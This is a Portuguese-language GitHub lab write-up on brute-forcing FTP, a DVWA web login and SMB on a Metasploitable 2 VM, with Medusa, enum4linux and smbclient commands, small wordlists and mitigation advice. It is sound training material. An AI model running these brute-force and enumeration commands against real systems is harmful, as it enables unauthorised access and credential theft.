# 🔐 Projeto de Testes de Segurança com Kali Linux, Medusa e Metasploitable 2

 Visão Geral

Este projeto demonstra, na prática, a execução de ataques de força bruta em um ambiente controlado utilizando o Kali Linux e a ferramenta Medusa.

O objetivo é compreender vulnerabilidades comuns em serviços de autenticação e propor medidas de mitigação.

---

##  Objetivos

* Simular ataques de força bruta em diferentes serviços
* Utilizar ferramentas de segurança ofensiva
* Realizar enumeração de serviços
* Documentar processos técnicos
* Criar portfólio no GitHub

---

##  Ambiente de Laboratório
Máquina           Função    IP             

 Kali Linux        Atacante  192.168.56.X   
Metasploitable 2 | Alvo     | 192.168.56.  

 VirtualBox com rede **Host-Only**



 Metodologia

1. Identificação de serviços ativos
2. Enumeração de informações
3. Execução de ataques de força bruta
4. Validação de acesso
5. Análise de vulnerabilidades

---

#  Ataque 1 — FTP Brute Force

## 📌 Objetivo

Descobrir credenciais de acesso via FTP.

## 🧪 Comando

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp
```

## 📷 Evidência

![FTP](images/ftp.png)



Credenciais válidas identificadas com sucesso.



# 🌐 Ataque 2 — DVWA (Login Web)

## 📌 Objetivo

Automatizar tentativas de login via formulário web.

## 🧪 Comando

```bash
medusa -h 192.168.56.102 -u admin -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m FAIL='Login failed'
```

## 📷 Evidência

![DVWA](images/dvwa.png)

## ✅ Resultado

Senha válida identificada:

```
password
```

## ⚠️ Observação

Durante os testes, foram identificados falsos positivos devido à resposta semelhante do servidor.

---

# 🖧 Ataque 3 — SMB Enumeração + Password Spraying

## 📌 Objetivo

Identificar usuários e testar credenciais via SMB.

## 🔎 Enumeração

```bash
enum4linux -a 192.168.56.102
```

## 🔐 Teste de acesso

```bash
smbclient -L //192.168.56.102 -N
```

## 📷 Evidência

![SMB](images/smb.png)

---

# 📂 Wordlists

## 🔑 Senhas

```
123456
password
teste
```

## 👤 Usuários

```
admin
msfadmin
user
```

---

# ⚠️ Vulnerabilidades Identificadas

* Senhas fracas
* Ausência de bloqueio por tentativas
* Serviços expostos (FTP, SMB)
* Falta de proteção contra brute force

 🛡️ Recomendações de Segurança

* Implementar políticas de senha forte
* Limitar tentativas de login
* Utilizar autenticação multifator (MFA)
* Monitorar logs de acesso
* Restringir serviços desnecessários



## SMB

![SMB](images/smb.png)

 📚 Aprendizados

* Funcionamento de ataques de força bruta
* Uso do Medusa para auditoria
* Enumeração de serviços SMB
* Importância da segurança em autenticação

 Conclusão

O projeto demonstrou como vulnerabilidades simples podem ser exploradas e reforçou a importância de boas práticas de segurança.

 Autor

Taynara Sales
